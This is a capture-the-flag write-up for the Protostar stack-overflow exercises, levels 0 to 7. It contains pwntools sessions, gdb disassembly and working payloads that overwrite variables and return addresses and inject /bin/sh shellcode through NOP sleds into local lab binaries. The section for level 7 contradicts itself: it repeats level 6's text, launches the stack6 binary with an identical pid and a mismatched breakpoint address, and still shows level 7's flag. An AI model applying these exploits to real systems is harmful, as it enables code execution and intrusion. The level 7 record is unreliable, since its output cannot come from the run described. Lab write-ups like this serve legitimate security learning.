> https://exploit.education/protostar/stack-zero/
## 0
I see that I need to overwrite the variable `v5` and I have access to `char s[64]` that is just above `v5`. So I will enter 65 non-zero characters to overflow:
```py
>>> from pwn import *
>>> p = process('./stack/stack0/stack0')
[+] Starting local process './stack/stack0/stack0': pid 1023
>>> p.sendline(b'a' * 0x41)
>>> p.recvline()
[*] Process './stack/stack0/stack0' stopped with exit code 0 (pid 1023)
b"you have changed the 'modified' variable\n"
>>> p.recvline()
b'FLAG{placeholder_stack0}\n'
```
## 1
Again, I need to overwrite some variable, now to a specific value. The program reads 0xff (too many characters) into a `char buf[64]`,
Then copies via `strcpy` to some other buffer that is just under the variable. If I write 64 characters then the wanted value, it will copy it into the other variable and overwrite what I want:
```py
>>> from pwn import *
>>> p = process('./stack/stack1/stack1')
[+] Starting local process './stack/stack1/stack1': pid 1076
>>> p.sendline(b'a' * 0x40 + p32(1633837924))
>>> p.recvline()
[*] Process './stack/stack1/stack1' stopped with exit code 0 (pid 1076)
b'you have correctly got the variable to the right value\n'
>>> p.recvline()
b'FLAG{placeholder_stack1}\n'
```
## 2
Just like stack1:
```py
>>> from pwn import *
>>> p = process('./stack/stack2/stack2')
[+] Starting local process './stack/stack2/stack2': pid 1149
>>> p.sendline(b'a' * 0x40 + p32(218762506))
>>> p.recvline()
[*] Process './stack/stack2/stack2' stopped with exit code 0 (pid 1149)
b'you have correctly modified the variable\n'
>>> p.recvline()
b'FLAG{placeholder_stack2}\n'
```
## 3
Just like stack0, but I just need to calculate the address of the function, so I turnedd off ASLR:
```py
pwndbg> i fun win
All functions matching regular expression "win":

Non-debugging symbols:
0x08049266  win
pwndbg> q
(wsl) erri4@Erri4:/mnt/c/users/erri4/documents/cyber_archives$ python3
Python 3.14.4 (main, Aug 20 2026, 10:41:58) [GCC 15.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> from pwn import *
>>> p = process('./stack/stack3/stack3')
[+] Starting local process './stack/stack3/stack3': pid 1119
>>> p.sendline(b'a' * 0x40 + p32(0x08049266))
>>> p.recvline()
[*] Process './stack/stack3/stack3' stopped with exit code 0 (pid 1119)
b'calling function pointer, jumping to 0x08049266\n'
>>> p.recvline()
b'code flow successfully changed\n'
>>> p.recvline()
b'FLAG{placeholder_stack3}\n'
```
## 4
This time, I need to overwrite the `return address` of main:
```ida
-0000000000000040     char s[64];
+0000000000000000     _DWORD __saved_registers;
+0000000000000004     _UNKNOWN *__return_address;
+0000000000000008     int argc;
+000000000000000C     const char **argv;
+0000000000000010     const char **envp;
```
But it's not immediately after `s`, there is `__saved_registers` in the middle. So I added 4 bytes:
```py
pwndbg> i fun win
All functions matching regular expression "win":

Non-debugging symbols:
0x08049256  win
pwndbg> q
(wsl) erri4@Erri4:/mnt/c/users/erri4/documents/cyber_archives$ python3
Python 3.14.4 (main, Aug 20 2026, 10:41:58) [GCC 15.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> from pwn import *
>>> p = process('./stack/stack4/stack4')
[+] Starting local process './stack/stack4/stack4': pid 1199
>>> p.sendline(b'a' * 0x44 + p32(0x08049256))
>>> p.recvline()
[*] Process './stack/stack4/stack4' stopped with exit code -11 (SIGSEGV) (pid 1199)
b'code flow successfully changed\n'
>>> p.recvline()
b'FLAG{placeholder_stack4}\n'
```
## 5
I need to create a shellcode and overwrite the return address to run it, so I will use pwn.shellcraft():
Let's find the address of the buffer:
```gdb
(gdb) disass main
Dump of assembler code for function main:
   0x08049176 <+0>:     push   ebp
   0x08049177 <+1>:     mov    ebp,esp
   0x08049179 <+3>:     sub    esp,0x40
   0x0804917c <+6>:     lea    eax,[ebp-0x40]
   0x0804917f <+9>:     push   eax
   0x08049180 <+10>:    call   0x8049050 <gets@plt>
   0x08049185 <+15>:    add    esp,0x4
   0x08049188 <+18>:    mov    eax,0x0
   0x0804918d <+23>:    leave
   0x0804918e <+24>:    ret
End of assembler dump.
(gdb) b *main+9
Breakpoint 1 at 0x804917f
(gdb) r
Breakpoint 1, 0x0804917f in main ()
(gdb) p/x $eax
$1 = 0xffffcc78
```
So the buffer is at `0xffffcc78`. Let's create a nopslide:
```py
>>> from pwn import *
>>> p = process('./stack/stack5/stack5')
[+] Starting local process './stack/stack5/stack5': pid 2120
>>> p.sendline(b'a'*0x44 + p32(0xffffcc78+256) + b'\x90'*256 + asm(shellcraft.sh()))
>>> p.interactive()
[*] Switching to interactive mode
$ cat ./stack/stack5/flag
FLAG{placeholder_stack5}
```
## 6
This time, I can't just do the same as `stack5` because the `&` check fails it (I tried).
But, I can return to the ret command then pop another address from the stack, so I will push two addresses to the stack:
```gdb
(gdb) disass getpath
Dump of assembler code for function getpath:
   0x080491a6 <+0>:     push   ebp
   0x080491a7 <+1>:     mov    ebp,esp
   0x080491a9 <+3>:     sub    esp,0x44
   0x080491ac <+6>:     push   0x804a008
   0x080491b1 <+11>:    call   0x8049050 <printf@plt>
   0x080491b6 <+16>:    add    esp,0x4
   0x080491b9 <+19>:    mov    eax,ds:0x804b230
   0x080491be <+24>:    push   eax
   0x080491bf <+25>:    call   0x8049060 <fflush@plt>
   0x080491c4 <+30>:    add    esp,0x4
   0x080491c7 <+33>:    lea    eax,[ebp-0x44]
   0x080491ca <+36>:    push   eax
   0x080491cb <+37>:    call   0x8049070 <gets@plt>
   0x080491d0 <+42>:    add    esp,0x4
   0x080491d3 <+45>:    mov    eax,DWORD PTR [ebp+0x4]
   0x080491d6 <+48>:    mov    DWORD PTR [ebp-0x4],eax
   0x080491d9 <+51>:    mov    eax,DWORD PTR [ebp-0x4]
   0x080491dc <+54>:    and    eax,0xbf000000
   0x080491e1 <+59>:    cmp    eax,0xbf000000
   0x080491e6 <+64>:    jne    0x8049200 <getpath+90>
   0x080491e8 <+66>:    mov    eax,DWORD PTR [ebp-0x4]
   0x080491eb <+69>:    push   eax
   0x080491ec <+70>:    push   0x804a01c
   0x080491f1 <+75>:    call   0x8049050 <printf@plt>
   0x080491f6 <+80>:    add    esp,0x8
   0x080491f9 <+83>:    push   0x1
   0x080491fb <+85>:    call   0x8049080 <_exit@plt>
   0x08049200 <+90>:    lea    eax,[ebp-0x44]
   0x08049203 <+93>:    push   eax
   0x08049204 <+94>:    push   0x804a028
   0x08049209 <+99>:    call   0x8049050 <printf@plt>
   0x0804920e <+104>:   add    esp,0x8
   0x08049211 <+107>:   nop
   0x08049212 <+108>:   leave
   0x08049213 <+109>:   ret
End of assembler dump.
(gdb) b *getpath+36
Breakpoint 1 at 0x80491ca
input path please:
Breakpoint 1, 0x080491ca in getpath ()
(gdb) p/x $eax
$1 = 0xffffcc6c
```
The address of `ret` is `0x08049213`
Then send the payload and nopslide:
```py
>>> from pwn import *
>>> p = process('./stack/stack6/stack6')
[+] Starting local process './stack/stack6/stack6': pid 2401
>>> p.recvuntil(": ")
b'input path please: '
>>> p.sendline(b'a'*0x48 + p32(0x08049213) + p32(0xffffcc6c+256) + b'\x90'*256 + asm(shellcraft.sh()))
>>> p.interactive()
[*] Switching to interactive mode
got path aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\x13\x92\x04\x08aaaa\x13\x92\x04\x08l\xcd\xff\xff\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90jhh///sh/bin\x89\xe3h\x01\x01\x01\x01\x814$ri\x01\x011\xc9Qj\x04Y\x01\xe1Q\x89\xe11\xd2j\x0bX̀
$ cat ./stack/stack6/flag
FLAG{placeholder_stack6}
```
## 7
This time, I can't just do the same as `stack5` because the `&` check fails it (I tried).
But, I can return to the ret command then pop another address from the stack, so I will push two addresses to the stack:
```gdb
(gdb) disass getpath
Dump of assembler code for function getpath:
   0x080491b6 <+0>:     push   ebp
   0x080491b7 <+1>:     mov    ebp,esp
   0x080491b9 <+3>:     sub    esp,0x44
   0x080491bc <+6>:     push   0x804a008
   0x080491c1 <+11>:    call   0x8049050 <printf@plt>
   0x080491c6 <+16>:    add    esp,0x4
   0x080491c9 <+19>:    mov    eax,ds:0x804b234
   0x080491ce <+24>:    push   eax
   0x080491cf <+25>:    call   0x8049060 <fflush@plt>
   0x080491d4 <+30>:    add    esp,0x4
   0x080491d7 <+33>:    lea    eax,[ebp-0x44]
   0x080491da <+36>:    push   eax
   0x080491db <+37>:    call   0x8049070 <gets@plt>
   0x080491e0 <+42>:    add    esp,0x4
   0x080491e3 <+45>:    mov    eax,DWORD PTR [ebp+0x4]
   0x080491e6 <+48>:    mov    DWORD PTR [ebp-0x4],eax
   0x080491e9 <+51>:    mov    eax,DWORD PTR [ebp-0x4]
   0x080491ec <+54>:    and    eax,0xb0000000
   0x080491f1 <+59>:    cmp    eax,0xb0000000
   0x080491f6 <+64>:    jne    0x8049210 <getpath+90>
   0x080491f8 <+66>:    mov    eax,DWORD PTR [ebp-0x4]
   0x080491fb <+69>:    push   eax
   0x080491fc <+70>:    push   0x804a01c
   0x08049201 <+75>:    call   0x8049050 <printf@plt>
   0x08049206 <+80>:    add    esp,0x8
   0x08049209 <+83>:    push   0x1
   0x0804920b <+85>:    call   0x8049080 <_exit@plt>
   0x08049210 <+90>:    lea    eax,[ebp-0x44]
   0x08049213 <+93>:    push   eax
   0x08049214 <+94>:    push   0x804a028
   0x08049219 <+99>:    call   0x8049050 <printf@plt>
   0x0804921e <+104>:   add    esp,0x8
   0x08049221 <+107>:   lea    eax,[ebp-0x44]
   0x08049224 <+110>:   push   eax
   0x08049225 <+111>:   call   0x8049090 <strdup@plt>
   0x0804922a <+116>:   add    esp,0x4
   0x0804922d <+119>:   leave
   0x0804922e <+120>:   ret
End of assembler dump.
(gdb) b *getpath+36
Breakpoint 1 at 0x80491ca
input path please:
Breakpoint 1, 0x080491ca in getpath ()
(gdb) p/x $eax
$1 = 0xffffcc6c
```
The address of `ret` is `0x0804922e`
Then send the payload and nopslide:
```py
>>> from pwn import *
>>> p = process('./stack/stack6/stack6')
[+] Starting local process './stack/stack6/stack6': pid 2401
>>> p.recvuntil(": ")
b'input path please: '
>>> p.sendline(b'a'*0x48 + p32(0x0804922e) + p32(0xffffcc6c+256) + b'\x90'*256 + asm(shellcraft.sh()))
>>> p.interactive()
[*] Switching to interactive mode
got path aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.\x92\x04\x08aaaa.\x92\x04\x08l\xcd\xff\xff\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90jhh///sh/bin\x89\xe3h\x01\x01\x01\x01\x814$ri\x01\x011\xc9Qj\x04Y\x01\xe1Q\x89\xe11\xd2j\x0bX̀
$ cat ./stack/stack7/flag
FLAG{placeholder_stack7}
```